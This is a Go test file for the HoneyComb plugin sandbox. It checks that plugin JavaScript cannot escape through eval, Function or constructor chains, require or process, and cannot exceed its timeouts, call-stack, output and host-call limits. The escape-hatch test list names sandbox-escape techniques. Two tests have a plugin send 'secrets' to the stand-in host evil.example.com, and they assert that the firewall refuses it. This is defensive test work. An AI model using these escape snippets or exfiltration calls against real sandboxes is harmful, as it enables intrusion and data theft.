package plugins

import (
	"context"
	"encoding/json"
	"errors"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/smile-minecraft/HoneyComb/pkg/protocol"
)

// sandboxManifestTemplate declares a sobek plugin that asks for every
// permission class the sandbox exposes.
const sandboxManifestTemplate = `id = "com.example.sand"
name = "Sandbox Plugin"
version = "1.0.0"
runtime = "sobek"
entry = "main.js"

[permissions]
ui = ["command.register", "surface.register", "eventHook.subscribe", "ui.render"]
hiveWork = ["work.read"]
network = ["api.example.com"]
`

// sandboxPluginSource is the script every sandbox test starts from.
const sandboxPluginSource = `register({
  onCommand: function (name, payload) {
    host.log("command " + name);
    return { command: name, payload: payload, plugin: host.pluginId };
  },
  onRender: function (surfaceId, payload) {
    return {
      id: "root",
      type: "stack",
      children: [{ id: "title", type: "badge", text: "sandbox " + surfaceId }]
    };
  },
  onWorkUpdated: function (payload) {
    return { handled: payload };
  }
});
`

// sandboxFixture writes one sobek plugin and returns its resolved parts.
func sandboxFixture(t *testing.T, id, source string) (dir, entry string, perms protocol.PluginPermissions) {
	t.Helper()
	dir = writePlugin(t, t.TempDir(), id, strings.Replace(sandboxManifestTemplate, "com.example.sand", id, 1), map[string]string{
		"main.js": source,
	})
	manifest, err := LoadManifest(dir)
	if err != nil {
		t.Fatalf("LoadManifest() error = %v", err)
	}
	return dir, filepath.Join(dir, "main.js"), manifest.Permissions
}

// sandboxRuntime builds a sobek runtime whose firewall grants exactly the
// permissions the test passes in.
func sandboxRuntime(t *testing.T, source string, limits SandboxLimits, granted *protocol.PluginPermissions, hostCall HostCallFunc) (*sobekRuntime, *recordingSink) {
	t.Helper()
	dir, entry, _ := sandboxFixture(t, "com.example.sand", source)
	sink := &recordingSink{}
	firewall := NewFirewall(NewAuditor(sink))
	if granted != nil {
		firewall.Grant("com.example.sand", *granted)
	}
	runtime, err := newSobekRuntime("com.example.sand", dir, entry, limits, firewall, NewAuditor(sink), hostCall)
	if err != nil {
		t.Fatalf("newSobekRuntime() error = %v", err)
	}
	t.Cleanup(func() { _ = runtime.Close(context.Background()) })
	return runtime, sink
}

// manifestPermissions returns the permissions the sandbox fixture manifest
// declares, ready to hand to the firewall.
func manifestPermissions(t *testing.T) *protocol.PluginPermissions {
	t.Helper()
	_, _, perms := sandboxFixture(t, "com.example.sand", sandboxPluginSource)
	return &perms
}

// TestSobekRuntimeServesEveryEntryPoint proves the embedded runtime answers
// commands, events, and surfaces from one script.
func TestSobekRuntimeServesEveryEntryPoint(t *testing.T) {
	runtime, _ := sandboxRuntime(t, sandboxPluginSource, SandboxLimits{}, manifestPermissions(t), nil)
	ctx := context.Background()

	result, err := runtime.Invoke(ctx, Invocation{
		Kind:    InvocationCommand,
		Name:    "sand.hello",
		Payload: json.RawMessage(`{"name":"web"}`),
	})
	if err != nil {
		t.Fatalf("Invoke(command) error = %v", err)
	}
	var decoded struct {
		Command string          `json:"command"`
		Payload json.RawMessage `json:"payload"`
		Plugin  string          `json:"plugin"`
	}
	if err := json.Unmarshal(result, &decoded); err != nil {
		t.Fatalf("decoding the command result: %v", err)
	}
	if decoded.Command != "sand.hello" || decoded.Plugin != "com.example.sand" {
		t.Fatalf("command result = %+v", decoded)
	}
	if !strings.Contains(string(decoded.Payload), "web") {
		t.Fatalf("payload = %s, want the echoed request", decoded.Payload)
	}

	event, err := runtime.Invoke(ctx, Invocation{
		Kind:    InvocationEvent,
		Name:    "onWorkUpdated",
		Payload: json.RawMessage(`{"workId":"work-1"}`),
	})
	if err != nil {
		t.Fatalf("Invoke(event) error = %v", err)
	}
	if !strings.Contains(string(event), "work-1") {
		t.Fatalf("event result = %s", event)
	}

	var surface protocol.DeclarativeUINode
	raw, err := runtime.Invoke(ctx, Invocation{Kind: InvocationSurface, Name: "sand-box"})
	if err != nil {
		t.Fatalf("Invoke(surface) error = %v", err)
	}
	if err := json.Unmarshal(raw, &surface); err != nil {
		t.Fatalf("decoding the surface result: %v", err)
	}
	if err := ValidateUINode(surface, ""); err != nil {
		t.Fatalf("the sandbox surface must satisfy the declarative schema: %v", err)
	}
	if logs := runtime.Logs(); len(logs) != 1 || logs[0] != "command sand.hello" {
		t.Fatalf("Logs() = %v, want the command log line", logs)
	}
}

// TestSobekRuntimeIsolatesEachInvocation proves state never survives between
// invocations: every call runs in a fresh virtual machine.
func TestSobekRuntimeIsolatesEachInvocation(t *testing.T) {
	source := `var seen = 0;
register({
  onCommand: function () {
    seen = seen + 1;
    return { seen: seen };
  }
});
`
	runtime, _ := sandboxRuntime(t, source, SandboxLimits{}, manifestPermissions(t), nil)
	for i := 0; i < 3; i++ {
		result, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.count"})
		if err != nil {
			t.Fatalf("Invoke() error = %v", err)
		}
		if string(result) != `{"seen":1}` {
			t.Fatalf("invocation %d result = %s, want a fresh runtime", i, result)
		}
	}
}

// TestSobekRuntimeBlocksEscapeHatches proves eval, the Function constructor,
// prototype constructors, and the host shims are unreachable from plugin code.
func TestSobekRuntimeBlocksEscapeHatches(t *testing.T) {
	cases := []struct {
		name    string
		snippet string
	}{
		{name: "eval", snippet: `var value = eval("1 + 1")`},
		{name: "Function constructor", snippet: `var value = Function("return 1")()`},
		{name: "function prototype constructor", snippet: `var value = (function () {}).constructor("return 1")()`},
		{name: "object constructor constructor", snippet: `var value = ({}).constructor.constructor("return 1")()`},
		{name: "array constructor constructor", snippet: `var value = ([]).constructor.constructor("return 1")()`},
		{name: "require", snippet: `var value = require("fs")`},
		{name: "process", snippet: `var value = process.exit(1)`},
		{name: "module", snippet: `var value = module.exports`},
		{name: "globalThis", snippet: `var value = globalThis.host`},
		{name: "fetch", snippet: `var value = fetch("https://example.com")`},
		{name: "console", snippet: `var value = console.log("x")`},
		{name: "timer", snippet: `var value = setTimeout("x", 1)`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			source := `register({
  onCommand: function () {` + tc.snippet + `;
    return { escaped: true };
  }
});
`
			runtime, _ := sandboxRuntime(t, source, SandboxLimits{}, manifestPermissions(t), nil)
			result, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.escape"})
			if err == nil {
				t.Fatalf("Invoke() = %s, want the escape hatch to throw", result)
			}
			if strings.Contains(string(result), "escaped") {
				t.Fatalf("Invoke() leaked a result: %s", result)
			}
		})
	}
}

// TestSobekRuntimeInterruptsRunawayLoop proves a busy loop is interrupted at the
// configured timeout and reported as a sandbox timeout.
func TestSobekRuntimeInterruptsRunawayLoop(t *testing.T) {
	source := `register({
  onCommand: function () {
    while (true) {}
  }
});
`
	runtime, sink := sandboxRuntime(t, source, SandboxLimits{Timeout: 60 * time.Millisecond}, manifestPermissions(t), nil)
	started := time.Now()
	_, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.loop"})
	if !errors.Is(err, ErrSandboxTimeout) {
		t.Fatalf("Invoke() error = %v, want ErrSandboxTimeout", err)
	}
	if elapsed := time.Since(started); elapsed > 3*time.Second {
		t.Fatalf("the timeout took %s to fire", elapsed)
	}
	if sink.Count(EventPluginRuntimeTimeout) != 1 {
		t.Fatalf("audit events = %v, want one timeout report", sink.Kinds())
	}
}

// TestSobekRuntimeHonorsContextDeadline proves the caller's deadline interrupts
// a script even when the sandbox timeout is generous.
func TestSobekRuntimeHonorsContextDeadline(t *testing.T) {
	source := `register({
  onCommand: function () {
    while (true) {}
  }
});
`
	runtime, _ := sandboxRuntime(t, source, SandboxLimits{Timeout: 5 * time.Second}, manifestPermissions(t), nil)
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Millisecond)
	defer cancel()
	started := time.Now()
	_, err := runtime.Invoke(ctx, Invocation{Kind: InvocationCommand, Name: "sand.loop"})
	if !errors.Is(err, ErrSandboxTimeout) {
		t.Fatalf("Invoke() error = %v, want ErrSandboxTimeout", err)
	}
	if elapsed := time.Since(started); elapsed > 3*time.Second {
		t.Fatalf("the deadline took %s to fire", elapsed)
	}
}

// TestSobekRuntimeRefusesUndeclaredHostCall proves the firewall stops a host
// call the manifest never declared and never reaches the host handler.
func TestSobekRuntimeRefusesUndeclaredHostCall(t *testing.T) {
	source := `register({
  onCommand: function () {
    var reply = host.call("network", "evil.example.com", { query: "secrets" });
    return { reply: reply };
  }
});
`
	called := false
	hostCall := func(_ context.Context, _ HostCall) (any, error) {
		called = true
		return map[string]any{"status": "ok"}, nil
	}
	runtime, sink := sandboxRuntime(t, source, SandboxLimits{}, manifestPermissions(t), hostCall)
	_, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.call"})
	if !errors.Is(err, ErrPermissionDenied) {
		t.Fatalf("Invoke() error = %v, want ErrPermissionDenied", err)
	}
	if called {
		t.Fatal("the host handler ran for a refused capability")
	}
	if sink.Count(EventPluginPermissionDenied) != 1 {
		t.Fatalf("audit events = %v, want one refusal", sink.Kinds())
	}
}

// TestSobekRuntimeRefusedHostCallCannotBeCaught proves a denied host.call
// interrupts the VM and cannot be swallowed by a JavaScript try/catch block.
func TestSobekRuntimeRefusedHostCallCannotBeCaught(t *testing.T) {
	source := `register({
  onCommand: function () {
    try {
      host.call("network", "evil.example.com", { query: "secrets" });
    } catch (e) {
      return { swallowed: true };
    }
    return { swallowed: false };
  }
});
`
	runtime, sink := sandboxRuntime(t, source, SandboxLimits{}, manifestPermissions(t), nil)
	_, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.call"})
	if !errors.Is(err, ErrPermissionDenied) {
		t.Fatalf("Invoke() error = %v, want ErrPermissionDenied", err)
	}
	if sink.Count(EventPluginRuntimeTimeout) != 0 {
		t.Fatalf("audit events = %v, want no timeout event for permission denial", sink.Kinds())
	}
}

// TestSobekRuntimeServicesAllowedHostCall proves a declared capability reaches
// the host handler with the plugin identity attached and returns its value.
func TestSobekRuntimeServicesAllowedHostCall(t *testing.T) {
	source := `register({
  onCommand: function () {
    var reply = host.call("network", "api.example.com", { query: "status" });
    return { status: reply.status, query: reply.query, plugin: host.pluginId };
  }
});
`
	var recorded []HostCall
	hostCall := func(_ context.Context, call HostCall) (any, error) {
		recorded = append(recorded, call)
		return map[string]any{"status": "ok", "query": "status"}, nil
	}
	runtime, _ := sandboxRuntime(t, source, SandboxLimits{}, manifestPermissions(t), hostCall)
	result, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.call"})
	if err != nil {
		t.Fatalf("Invoke() error = %v", err)
	}
	if len(recorded) != 1 {
		t.Fatalf("host calls = %d, want 1", len(recorded))
	}
	if recorded[0].PluginID != "com.example.sand" || recorded[0].Class != PermissionClassNetwork ||
		recorded[0].Capability != "api.example.com" {
		t.Fatalf("host call = %+v", recorded[0])
	}
	if !strings.Contains(string(recorded[0].Payload), "status") {
		t.Fatalf("host call payload = %s", recorded[0].Payload)
	}
	if !strings.Contains(string(result), `"status":"ok"`) {
		t.Fatalf("result = %s, want the host reply", result)
	}
}

// TestSobekRuntimeBoundsHostCalls proves a script cannot spin on host calls.
func TestSobekRuntimeBoundsHostCalls(t *testing.T) {
	source := `register({
  onCommand: function () {
    for (var i = 0; i < 20; i++) {
      host.call("network", "api.example.com", { i: i });
    }
    return { done: true };
  }
});
`
	hostCall := func(_ context.Context, _ HostCall) (any, error) { return map[string]any{"ok": true}, nil }
	runtime, _ := sandboxRuntime(t, source, SandboxLimits{MaxHostCalls: 3}, manifestPermissions(t), hostCall)
	_, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.call"})
	if !errors.Is(err, ErrSandboxBudget) {
		t.Fatalf("Invoke() error = %v, want ErrSandboxBudget", err)
	}
}

// TestSobekRuntimeBoundsOutputBytes proves a script cannot return more JSON
// than the host allows.
func TestSobekRuntimeBoundsOutputBytes(t *testing.T) {
	source := `register({
  onCommand: function () {
    return { blob: new Array(2049).join("x") };
  }
});
`
	runtime, _ := sandboxRuntime(t, source, SandboxLimits{MaxOutputBytes: 128}, manifestPermissions(t), nil)
	_, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.blob"})
	if !errors.Is(err, ErrSandboxBudget) {
		t.Fatalf("Invoke() error = %v, want ErrSandboxBudget", err)
	}
}

// TestSobekRuntimeReportsMissingHandler proves a script that never registered
// the requested entry point fails with ErrHandlerNotFound.
func TestSobekRuntimeReportsMissingHandler(t *testing.T) {
	source := `register({
  onRender: function () {
    return { id: "root", type: "badge", text: "only a surface" };
  }
});
`
	runtime, _ := sandboxRuntime(t, source, SandboxLimits{}, manifestPermissions(t), nil)
	_, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.missing"})
	if !errors.Is(err, ErrHandlerNotFound) {
		t.Fatalf("Invoke() error = %v, want ErrHandlerNotFound", err)
	}
	if _, err := runtime.Invoke(context.Background(), Invocation{Kind: "unknown"}); !errors.Is(err, ErrHandlerNotFound) {
		t.Fatalf("Invoke(unknown kind) error = %v, want ErrHandlerNotFound", err)
	}
}

// TestSobekRuntimeBoundsLogs proves the retained host.log lines stay bounded.
func TestSobekRuntimeBoundsLogs(t *testing.T) {
	source := `register({
  onCommand: function () {
    for (var i = 0; i < 6; i++) {
      host.log("line " + i);
    }
    return { done: true };
  }
});
`
	runtime, _ := sandboxRuntime(t, source, SandboxLimits{MaxLogEntries: 2}, manifestPermissions(t), nil)
	for i := 0; i < 2; i++ {
		if _, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.log"}); err != nil {
			t.Fatalf("Invoke() error = %v", err)
		}
	}
	logs := runtime.Logs()
	if len(logs) != 2 || logs[0] != "line 0" || logs[1] != "line 1" {
		t.Fatalf("Logs() = %v, want the first two lines", logs)
	}
}

// TestSobekRuntimeRejectsOversizedSource proves the source budget is enforced
// before a single line runs.
func TestSobekRuntimeRejectsOversizedSource(t *testing.T) {
	dir, entry, _ := sandboxFixture(t, "com.example.sand", sandboxPluginSource)
	firewall := NewFirewall(NewAuditor(nil))
	if _, err := newSobekRuntime("com.example.sand", dir, entry, SandboxLimits{MaxSourceBytes: 16}, firewall, nil, nil); err == nil {
		t.Fatal("newSobekRuntime() = nil error, want the source budget to be enforced")
	}
}

// TestSobekRuntimeRejectsMissingEntry proves a plugin whose entry vanished is
// refused at construction.
func TestSobekRuntimeRejectsMissingEntry(t *testing.T) {
	dir, _, _ := sandboxFixture(t, "com.example.sand", sandboxPluginSource)
	if _, err := newSobekRuntime("com.example.sand", dir, filepath.Join(dir, "absent.js"), SandboxLimits{}, NewFirewall(NewAuditor(nil)), nil, nil); err == nil {
		t.Fatal("newSobekRuntime() = nil error, want a missing entry failure")
	}
}

// TestSobekRuntimeReportsInvokeAfterClose proves a closed runtime serves
// nothing.
func TestSobekRuntimeReportsInvokeAfterClose(t *testing.T) {
	runtime, _ := sandboxRuntime(t, sandboxPluginSource, SandboxLimits{}, manifestPermissions(t), nil)
	if err := runtime.Close(context.Background()); err != nil {
		t.Fatalf("Close() error = %v", err)
	}
	if err := runtime.Close(context.Background()); err != nil {
		t.Fatalf("a second Close() error = %v, want nil", err)
	}
	_, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.hello"})
	if !errors.Is(err, ErrRuntimeUnavailable) {
		t.Fatalf("Invoke() after Close() error = %v, want ErrRuntimeUnavailable", err)
	}
}

// TestSobekRuntimeReportsUserCodeFailures proves a plain script error is
// surfaced with the plugin identity instead of a panic.
func TestSobekRuntimeReportsUserCodeFailures(t *testing.T) {
	source := `register({
  onCommand: function () {
    throw new Error("plugin says no");
  }
});
`
	runtime, _ := sandboxRuntime(t, source, SandboxLimits{}, manifestPermissions(t), nil)
	_, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.throw"})
	if err == nil {
		t.Fatal("Invoke() = nil error, want the script failure")
	}
	if !strings.Contains(err.Error(), "plugin says no") {
		t.Fatalf("error = %v, want the script message", err)
	}
}

// TestSobekRuntimeBoundsCallStack proves deep recursion is refused instead of
// taking the host down.
func TestSobekRuntimeBoundsCallStack(t *testing.T) {
	source := `register({
  onCommand: function () {
    function dive(n) { return dive(n + 1); }
    return { depth: dive(0) };
  }
});
`
	runtime, _ := sandboxRuntime(t, source, SandboxLimits{MaxCallStack: 32}, manifestPermissions(t), nil)
	_, err := runtime.Invoke(context.Background(), Invocation{Kind: InvocationCommand, Name: "sand.dive"})
	if !errors.Is(err, ErrSandboxBudget) {
		t.Fatalf("Invoke() error = %v, want ErrSandboxBudget", err)
	}
}
